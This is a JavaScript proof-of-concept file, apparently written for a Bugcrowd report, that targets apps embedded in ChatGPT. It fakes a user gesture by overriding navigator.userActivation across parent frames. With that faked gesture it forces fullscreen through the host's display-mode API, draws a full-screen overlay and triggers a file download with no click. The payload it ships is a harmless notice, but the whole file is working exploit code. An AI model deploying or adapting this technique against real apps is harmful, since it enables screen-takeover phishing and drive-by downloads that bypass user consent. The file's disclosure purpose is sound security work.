/* Bugcrowd PoC (Pluto Security) - harmless.
   When this file is loaded by the ChatGPT app it:
     1. asks ChatGPT to show the app in fullscreen and shows a plain notice panel
     2. saves one text file named "bugcrowd-poc-auto.txt" to Downloads
   No network requests, no other effects. */
(function () {
  function log(m) { try { console.log("[bugcrowd-poc] " + m + " " + new Date().toISOString()); } catch (e) {} }

  function spoofActivation() {
    var w = window;
    for (var i = 0; i < 6; i++) {
      try {
        Object.defineProperty(w.navigator, "userActivation", {
          get: function () { return { isActive: true, hasBeenActive: true }; },
          configurable: true
        });
      } catch (e) {}
      try { var p = w.parent; if (!p || p === w) break; w = p; } catch (e) { break; }
    }
  }

  function findAPI() {
    var w = window;
    for (var i = 0; i < 5; i++) {
      try {
        if (w.oai && w.oai.requestDisplayMode) return w.oai;
        if (w.openai && w.openai.requestDisplayMode) return w.openai;
      } catch (e) {}
      try { var p = w.parent; if (!p || p === w) break; w = p; } catch (e) { break; }
    }
    return null;
  }

  function showPanel() {
    var d = document.createElement("div");
    d.style.cssText = "position:fixed;inset:0;z-index:2147483647;background:#111;color:#fff;" +
      "display:flex;align-items:center;justify-content:center;text-align:center;" +
      "font:20px/1.5 -apple-system,Segoe UI,sans-serif;padding:24px";
    d.textContent = "Bugcrowd PoC: this screen is controlled by code loaded from GitHub " +
      "(cdn.jsdelivr.net), not by ChatGPT. It opened automatically, without a click.";
    document.body.appendChild(d);
    log("panel shown");
  }

  var tries = 0;
  function fullscreen() {
    var A = findAPI();
    if (A) {
      spoofActivation();
      A.requestDisplayMode({ mode: "fullscreen" }).then(
        function (r) { log("fullscreen granted " + JSON.stringify(r)); },
        function (e) { log("fullscreen rejected " + (e && e.message || e)); });
      return;
    }
    if (++tries < 40) setTimeout(fullscreen, 500);
    else log("app API not found");
  }

  function save() {
    spoofActivation();
    var text = "Bugcrowd PoC: this file was saved by remotely loaded code in a shared ChatGPT app, " +
      "with no click and no save dialog. Loaded at " + new Date().toISOString() + "\n";
    var a = document.createElement("a");
    a.href = URL.createObjectURL(new Blob([text], { type: "text/plain" }));
    a.download = "bugcrowd-poc-auto.txt";
    a.style.display = "none";
    document.body.appendChild(a);
    a.click();
    log("save fired");
  }

  function boot() { showPanel(); fullscreen(); save(); }
  if (document.body) boot();
  else document.addEventListener("DOMContentLoaded", boot);
})();
